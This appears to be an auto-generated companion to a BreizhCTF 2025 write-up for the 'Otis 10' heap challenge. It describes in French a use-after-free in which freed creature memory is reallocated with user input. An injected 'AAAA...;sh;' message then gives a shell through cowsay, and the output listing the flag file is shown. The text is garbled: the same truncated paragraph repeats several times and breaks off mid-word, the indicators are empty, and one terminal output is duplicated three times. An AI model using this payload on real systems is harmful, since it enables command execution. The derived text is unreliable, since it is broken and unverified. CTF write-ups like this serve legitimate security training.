# pwn - Otis 10

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-153155F258C236AB`
> Repository: BreizhCTF/breizhctf-2025
> Original path: pwn/otis-10/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/pwn/otis-10/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

Le menu présente plusieurs options : Parmi ces options, "Se retransformer en vache" contient une vulnérabilité. Voici son code : En effet, après avoir appelé free(creature) le pointeur creature n'est pas remis à NULL, il est toujours utilisable, notamment par la fonction roaaar. Il y a donc un use-after-free. Maintenant que la zone mémoire pointée par creature est libéré, il est possible d'allouer de la donnée contrôlée au même endroit et par conséquent maîtriser le contenu de creature->name. La fonction moo alloue un buffer de 96 octets pour contenir l'entrée utilisateur. Le type creature_t fait également 96 octets. L'allocation du buffer dans moo peut donc se faire au même emplacement mémo

## Concept

Le menu présente plusieurs options : Parmi ces options, "Se retransformer en vache" contient une vulnérabilité. Voici son code : En effet, après avoir appelé free(creature) le pointeur creature n'est pas remis à NULL, il est toujours utilisable, notamment par la fonction roaaar. Il y a donc un use-after-free. Maintenant que la zone mémoire pointée par creature est libéré, il est possible d'allouer de la donnée contrôlée au même endroit et par conséquent maîtriser le contenu de creature->name. La fonction moo alloue un buffer de 96 octets pour contenir l'entrée utilisateur. Le type creature_t fait également 96 octets. L'allocation du buffer dans moo peut donc se faire au même emplacement mémo

## Objective

Reproduce the documented solution for pwn - Otis 10 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnérabilité
- Vulnérabilité (command 2)
- Vulnérabilité (command 3)

## Phases

### analysis: Vulnérabilité

Le menu présente plusieurs options : Parmi ces options, "Se retransformer en vache" contient une vulnérabilité. Voici son code : En effet, après avoir appelé free(creature) le pointeur creature n'est pas remis à NULL, il est toujours utilisable, notamment par la fonction roaaar. Il y a donc un use-after-free. Maintenant que la zone mémoire pointée par creature est libéré, il est possible d'allouer de la donnée contrôlée au même endroit et par conséquent maîtriser le contenu de creature->name. La

Documented artifact:
=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter

**Expected:** === Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> n
Vous vous transformez en daemon.cow

=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> v
=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> m
Message : AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA;sh;
 ______________________________________

 --------------------------------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> r
cowsay: Could not find  cowfile!
$ ls -la
total 28
drwxr-xr-x 1 root root    16 Feb 25 21:56 .
drwxr-xr-x 1 root root     0 Feb 25 21:56 ..
-r-xr-xr-x 1 root root 20720 Feb 25 21:47 challenge
-r--r--r-- 1 root root    39 Feb 25 21:41 flag.t

### analysis: Vulnérabilité (command 2)

Le menu présente plusieurs options : Parmi ces options, "Se retransformer en vache" contient une vulnérabilité. Voici son code : En effet, après avoir appelé free(creature) le pointeur creature n'est pas remis à NULL, il est toujours utilisable, notamment par la fonction roaaar. Il y a donc un use-after-free. Maintenant que la zone mémoire pointée par creature est libéré, il est possible d'allouer de la donnée contrôlée au même endroit et par conséquent maîtriser le contenu de creature->name. La

```c
case 'v':
    free(creature);
    break;
```

**Expected:** === Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> n
Vous vous transformez en daemon.cow

=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> v
=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> m
Message : AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA;sh;
 ______________________________________

 --------------------------------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> r
cowsay: Could not find  cowfile!
$ ls -la
total 28
drwxr-xr-x 1 root root    16 Feb 25 21:56 .
drwxr-xr-x 1 root root     0 Feb 25 21:56 ..
-r-xr-xr-x 1 root root 20720 Feb 25 21:47 challenge
-r--r--r-- 1 root root    39 Feb 25 21:41 flag.t

### analysis: Vulnérabilité (command 3)

Le menu présente plusieurs options : Parmi ces options, "Se retransformer en vache" contient une vulnérabilité. Voici son code : En effet, après avoir appelé free(creature) le pointeur creature n'est pas remis à NULL, il est toujours utilisable, notamment par la fonction roaaar. Il y a donc un use-after-free. Maintenant que la zone mémoire pointée par creature est libéré, il est possible d'allouer de la donnée contrôlée au même endroit et par conséquent maîtriser le contenu de creature->name. La

```c
typedef struct {
    char msg[32];
    char name[64];
} creature_t;
```

**Expected:** === Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> n
Vous vous transformez en daemon.cow

=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> v
=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> m
Message : AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA;sh;
 ______________________________________

 --------------------------------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
=== Otis 10 ===
n : Nouvelle créature
v : Se retransformer en vache
r : Roaaar !
m : Meuh !
q : Quitter
> r
cowsay: Could not find  cowfile!
$ ls -la
total 28
drwxr-xr-x 1 root root    16 Feb 25 21:56 .
drwxr-xr-x 1 root root     0 Feb 25 21:56 ..
-r-xr-xr-x 1 root root 20720 Feb 25 21:47 challenge
-r--r--r-- 1 root root    39 Feb 25 21:41 flag.t

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `pwn/otis-10/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/pwn/otis-10/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
